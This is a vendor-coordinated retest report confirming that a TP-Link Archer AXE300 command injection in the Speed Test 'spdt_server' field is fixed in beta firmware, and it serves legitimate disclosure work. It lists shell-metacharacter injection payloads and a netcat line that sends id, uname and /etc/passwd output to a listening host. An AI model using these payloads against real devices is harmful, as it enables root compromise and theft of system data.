# Archer AXE300 — beta firmware retest: ISP Speed Test command injection

**Retest date:** 2026-11-30
**Device:** TP-Link Archer AXE300 v1.0, gateway `192.168.0.1`
**Authorization:** Owner's own hardware; testing performed with the owner's explicit permission and web UI credential.
**Beta image:** `axe300v1-up-ver1-0-11-P1[20261120-rel25008]_1024_nosign_2026-11-20_15.13.18.zip`
**SHA-256 of extracted `.bin`:** `05a745721d42c90f91e89a3ebf131bb12b0116f2f5c7c5d66ef834bfb9231fc0`

---

## Disclosure status

This document records a vendor-coordinated retest of a finding already published in this
repository. TP-Link supplied the pre-release build privately and asked for verification. The
direct URL of that image is intentionally not reproduced here, and no CVE or public advisory
had been issued at the time of the retest. The other repository documents now point to this
file for the fix status.

## Vendor-facing summary

We retested the reported authenticated command injection in the Archer AXE300's ISP Speed
Test (`spdt_server` → `sys.fork_call` → root shell) on the beta firmware supplied by
TP-Link. **The reported vulnerability is fixed in the beta build.**

- Firmware before: `1.0.11 Build 20241115 rel.76431(5553)` — injection confirmed (sleep
  injection produced a 5.066 s and 8.063 s response delay).
- Firmware after: `1.0.11 Build 20261120 rel.25008(5553)` — no command execution observed.
- The unmodified published PoC now reports `no timing signal`.
- Seven injection variants (semicolon, `&&`, pipe, backtick, `$()`, newline, sleep 8) all
  failed to produce any delay above baseline.
- The independent output-exfiltration proof returned zero bytes.
- The Speed Test endpoint remains functional; the fix did not simply disable the feature.

No remaining problems were found in the reported attack path. We support TP-Link assigning a
CVE and publishing the fixed build. Detail below.

---

## 1. Scope

One finding was retested: **Finding 1** of `REPORT.md`, authenticated OS command injection in
the ISP Speed Test via the `spdt_server` request field to
`POST /cgi-bin/luci/;stok=<token>/admin/speedtest?form=speedtest` (`operation=start`).

The secondary findings in `REPORT.md` §3–5 (SSH accepting the web credential, group-0
escalation via a root-executed cron script, and cleartext SMTP credential disclosure) are
separate issues and were **not** part of this retest. No conclusion is offered on them.

## 2. Method

1. Confirmed the live device was on the vulnerable build and that the attack still worked.
2. Flashed the beta image through the router's own web UI upload endpoint.
3. Confirmed the running firmware had changed to the beta build.
4. Replayed the original timing oracle and the original output-exfiltration proof, then
   tried additional shell metacharacter variants.
5. Confirmed the Speed Test endpoint still accepts and starts a normal test.

The published PoC (`poc/axe300_spdt_poc.py`) was used unmodified for the canonical check.
Because the router permits one admin session at a time, scripted clients logged in with the
same `confirm:true` override the vendor's own web UI sends when replacing an existing session.
No credential or session value is reproduced in this report.

## 3. Flash verification

The beta was uploaded to the router's web UI upgrade endpoint:

```
POST /cgi-bin/luci/;stok=<token>/admin/firmware?form=save_upgrade
Content-Type: multipart/form-data
fields: operation=firmware, keep=on, image=<beta .bin>
response: {"success":true}
```

The device rebooted and returned:

```
before: 1.0.11 Build 20241115 rel.76431(5553)
after:  1.0.11 Build 20261120 rel.25008(5553)
```

## 4. Before / after evidence

Timing oracle (wall-clock duration of the injected `start` request):

| Stage | Payload in `spdt_server` | Response time | Interpretation |
|---|---|---|---|
| Before flash | `http://127.0.0.1:9` | 0.062 s | baseline |
| Before flash | `http://127.0.0.1:9;sleep 5` | 5.066 s | command executed |
| Before flash | `http://127.0.0.1:9;sleep 8` | 8.063 s | command executed, linear with delay |
| After flash | `http://127.0.0.1:9` | 0.054 s | baseline |
| After flash | `http://127.0.0.1:9;sleep 5` | 0.054 s | no execution |
| After flash | `http://127.0.0.1:9;sleep 8` | 0.071 s | no execution |

Canonical PoC, run unmodified against the beta:

```
$ python3 poc/axe300_spdt_poc.py --host 192.168.0.1 --password '<credential>' --sleep 5
[*] logging in to 192.168.0.1 ...
[+] authenticated, session token acquired (32 chars)
[*] baseline request: 0.057 s
[+] injected 'sleep 5': request returned after 0.052 s (baseline was 0.057 s)
[-] no timing signal: this build may not be vulnerable, or the sleep did not execute.
[*] speed test stopped
```

Additional metacharacter variants after flash (all against the same baseline of 0.054 s):

| `spdt_server` payload | Response time | Result |
|---|---|---|
| `http://127.0.0.1:9 && sleep 5` | 0.055 s | no execution |
| `http://127.0.0.1:9\|sleep 5` | 0.055 s | no execution |
| `` http://127.0.0.1:9`sleep 5` `` | 0.182 s | no execution |
| `http://127.0.0.1:9$(sleep 5)` | 0.052 s | no execution |
| `http://127.0.0.1:9<newline>sleep 5` | 0.057 s | no execution |

The largest deviation from baseline was 0.128 s, far below the 5 s requested delay.

## 5. Output exfiltration proof

The original report's second proof method was replayed. A listener was started on the test
host, and this payload was sent through the same endpoint:

```
http://127.0.0.1:9;(id; uname -a; head -2 /etc/passwd) | nc <test-host> 4530 ; true
```

On the vulnerable firmware this returned `uid=0(root) gid=0(root)`, the kernel version and
`/etc/passwd` entries. Against the beta firmware the listener received **0 bytes**.

## 6. Functional check

The fix did not remove the Speed Test feature. A benign start request returned a start time:

```
start -> {'success': True, 'data': {'start_time': '1796085305'}}
read  -> {'success': True, 'data': {'status': 'fail', 'is_first': False}}
```

(`status: fail` is the expected result for the unreachable example host used in this check.)

## 7. Conclusion

The command injection reported in the Archer AXE300's ISP Speed Test is **resolved** in beta
firmware `1.0.11 Build 20261120 rel.25008(5553)`. The same request path that previously gave
a root shell now produces no command execution across the tested payload variants.

Recommendations to TP-Link:

1. Assign a CVE and add model AXE300 / affected builds `<= 1.0.11 Build 20241115` to
   FAQ 4935 or a model-specific advisory.
2. Publish the fixed build on the AXE300 support page and mark the beta as the fixed version.
3. Add a regression test that asserts shell metacharacters in `spdt_server` are rejected or
   escaped, so the fix cannot silently regress in later builds.

## 8. Limitations

- Testing covered the reported `spdt_server` path only. Other `sys.fork_call` and
  `os.execute` call sites in `/usr/lib/lua/luci/model/` were not audited on the beta build.
- The secondary findings listed in `REPORT.md` §3–5 were not retested.
- The beta image is unsigned (`nosign` in the filename); this retest says nothing about the
  firmware signing or secure-boot posture.
